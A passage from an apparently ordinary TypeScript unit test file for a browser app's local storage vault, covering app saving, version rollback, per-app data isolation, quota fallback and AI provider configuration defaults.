    expect(checkRemixSharePolicy(harmful)).toMatchObject({ allowed: false });
    expect(checkRemixSharePolicy(harmful).blockedReason).toMatch(/harmful/i);

    const empty = checkRemixSharePolicy(makeApp('e', { versions: [] }));
    expect(empty.allowed).toBe(false);
    expect(empty.blockedReason).toBeTruthy();
  });
});

describe('storage vault', () => {
  it('saves and upserts apps', () => {
    expect(loadApps()).toEqual([]);
    saveApp(makeApp('a'));
    saveApp(makeApp('b'));
    expect(loadApps().map((a) => a.id)).toEqual(['a', 'b']);
    const apps = saveApp({ ...makeApp('a'), description: 'changed' });
    expect(apps).toHaveLength(2);
    expect(loadApps()[0].description).toBe('changed');
  });

  it('ignores corrupt vault data', () => {
    localStorage.setItem('pocketplay:v1:apps', '{not json');
    expect(loadApps()).toEqual([]);
    localStorage.setItem('pocketplay:v1:apps', JSON.stringify([{ nope: true }, makeApp('ok')]));
    expect(loadApps().map((a) => a.id)).toEqual(['ok']);
  });

  it('Time Machine rollback preserves every version and moves currentVersion', () => {
    const app = makeApp('tm', {
      currentVersion: 3,
      versions: [makeVersion(1), makeVersion(2), makeVersion(3)],
    });
    saveApp(app);

    const back = rollbackAppVersion('tm', 1)!;
    expect(back.currentVersion).toBe(1);
    expect(back.versions.map((v) => v.version)).toEqual([1, 2, 3]);
    expect(back.updatedAt).toBeGreaterThan(app.updatedAt);
    expect(loadApps()[0].currentVersion).toBe(1);

    const forward = rollbackAppVersion('tm', 3)!;
    expect(forward.currentVersion).toBe(3);
    expect(forward.versions).toHaveLength(3);

    expect(rollbackAppVersion('tm', 99)).toBeNull();
    expect(rollbackAppVersion('missing', 1)).toBeNull();
    expect(loadApps()[0].currentVersion).toBe(3);
  });

  it('deleteApp frees the per-app data vault only for that app', () => {
    saveApp(makeApp('a'));
    saveApp(makeApp('b'));
    setAppStorageValue('a', 'k', 1);
    setAppStorageValue('b', 'k', 2);

    const left = deleteApp('a');
    expect(left.map((a) => a.id)).toEqual(['b']);
    expect(localStorage.getItem('pocketplay:v1:appdata:a')).toBeNull();
    expect(getAppStorageData('a')).toEqual({});
    expect(getAppStorageData('b')).toEqual({ k: 2 });
  });

  it('per-app data helpers set, remove and isolate keys', () => {
    setAppStorageValue('a', 'x', { deep: [1] });
    setAppStorageValue('a', 'y', 'v');
    expect(getAppStorageData('a')).toEqual({ x: { deep: [1] }, y: 'v' });
    removeAppStorageValue('a', 'x');
    expect(getAppStorageData('a')).toEqual({ y: 'v' });
    removeAppStorageValue('a', 'y');
    expect(localStorage.getItem('pocketplay:v1:appdata:a')).toBeNull();
  });

  it('computeAppFootprintBytes sums all version HTML plus stored data JSON', () => {
    const app = makeApp('fp', {
      currentVersion: 2,
      versions: [makeVersion(1, '<p>héllo</p>'), makeVersion(2, '<p>two</p>')],
    });
    const htmlBytes = new TextEncoder().encode('<p>héllo</p>').length + new TextEncoder().encode('<p>two</p>').length;
    expect(computeAppFootprintBytes(app)).toBe(htmlBytes);

    setAppStorageValue('fp', 'score', 12345);
    const dataBytes = new TextEncoder().encode(localStorage.getItem('pocketplay:v1:appdata:fp')!).length;
    expect(dataBytes).toBeGreaterThan(0);
    expect(computeAppFootprintBytes(app)).toBe(htmlBytes + dataBytes);
  });

  it('persists preferences and provider config with safe defaults', () => {
    expect(loadPreferences().viewMode).toBe('grid');
    expect(savePreferences({ creatorName: 'Zed', wallpaper: 'solar-ember' }).creatorName).toBe('Zed');
    expect(loadPreferences()).toMatchObject({ creatorName: 'Zed', wallpaper: 'solar-ember', viewMode: 'grid' });

    expect(loadProviderConfig()).toEqual({ mode: 'builtin-smart' });
    saveProviderConfig({ mode: 'pollinations', model: 'openai' });
    expect(loadProviderConfig()).toEqual({ mode: 'pollinations', model: 'openai' });
    saveProviderConfig({ mode: 'openrouter', model: 'qwen/qwen3-coder:free', apiKey: 'sk-or-test' });
    expect(loadProviderConfig()).toEqual({ mode: 'openrouter', model: 'qwen/qwen3-coder:free', apiKey: 'sk-or-test' });
    saveProviderConfig({ mode: 'ollama', endpoint: 'http://localhost:11434', model: 'llama3' });
    expect(loadProviderConfig()).toEqual({ mode: 'ollama', endpoint: 'http://localhost:11434', model: 'llama3' });
    localStorage.setItem('pocketplay:v1:provider', JSON.stringify({ mode: 'bogus' }));
    expect(loadProviderConfig()).toEqual({ mode: 'builtin-smart' });

    // Default is the offline engine: nothing is sent anywhere until the user picks a provider.
    // A developer .env.local key is an explicit local opt-in.
    expect(getDefaultProviderConfig({ isTestEnv: false, env: {} })).toEqual({ mode: 'builtin-smart' });
    expect(
      getDefaultProviderConfig({
        isTestEnv: false,
        env: { VITE_OPENROUTER_API_KEY: 'sk-or-env' },
      }),
    ).toEqual({
      mode: 'openrouter',
      apiKey: 'sk-or-env',
      model: 'qwen/qwen3-coder:free',
    });
    expect(getDefaultProviderConfig({ isTestEnv: true, env: { VITE_OPENROUTER_API_KEY: 'sk-or-env' } })).toEqual({
      mode: 'builtin-smart',
    });
  });

  it('never switches a saved offline engine to a network provider', () => {
    saveProviderConfig({ mode: 'builtin-smart' });
    const prefs = migrateLegacyProviderIfNeeded(loadPreferences());
    expect(prefs.providerMigratedV2).toBe(true);
    expect(loadProviderConfig()).toEqual({ mode: 'builtin-smart' });
  });

  it('resetVault wipes apps and app data but keeps preferences', () => {
    saveApp(makeApp('a'));
    setAppStorageValue('a', 'k', 1);
    savePreferences({ creatorName: 'Zed' });
    resetVault();
    expect(loadApps()).toEqual([]);
    expect(getAppStorageData('a')).toEqual({});
    expect(loadPreferences().creatorName).toBe('Zed');
  });

  it('falls back to in-memory storage when localStorage throws', () => {
    const spy = vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
      throw new Error('QuotaExceededError');
    });
    try {
      saveApp(makeApp('mem'));
      setAppStorageValue('mem', 'k', 'v');
      expect(loadApps().map((a) => a.id)).toEqual(['mem']);
      expect(getAppStorageData('mem')).toEqual({ k: 'v' });
    } finally {
      spy.mockRestore();
    }
    deleteApp('mem');
    expect(loadApps()).toEqual([]);
    expect(getAppStorageData('mem')).toEqual({});
  });

  it('keeps the newest vault when localStorage fills up (no silent revert to an older save)', () => {
    saveApp(makeApp('q'));
    expect(isAppVaultPersisted()).toBe(true);
    const spy = vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
      throw new Error('QuotaExceededError');
    });
    try {
      const v2 = makeApp('q', { currentVersion: 2, versions: [makeVersion(1), makeVersion(2)] });
      saveApp(v2);
      expect(isAppVaultPersisted()).toBe(false);
      expect(loadApps()[0].currentVersion).toBe(2);
      expect(loadApps()[0].versions.map((v) => v.version)).toEqual([1, 2]);
      expect(saveApps(loadApps())).toBe(false);
    } finally {
      spy.mockRestore();
    }
    // Once space frees up, the next save persists again and clears the memory copy.
    expect(saveApps(loadApps())).toBe(true);
    expect(isAppVaultPersisted()).toBe(true);
    expect(JSON.parse(localStorage.getItem('pocketplay:v1:apps')!)[0].currentVersion).toBe(2);
  });

  it('caps stored versions at 20, keeping v1, the active version and the newest', () => {
    const versions = Array.from({ length: 30 }, (_, i) => makeVersion(i + 1));
    saveApp(makeApp('many', { currentVersion: 5, versions }));
    const kept = loadApps()[0].versions.map((v) => v.version);
    expect(kept).toHaveLength(MAX_APP_VERSIONS);
    expect(kept).toContain(1);
    expect(kept).toContain(5);
    expect(kept).toContain(30);
    expect(kept).not.toContain(12);
    expect(loadApps()[0].currentVersion).toBe(5);
  });
});
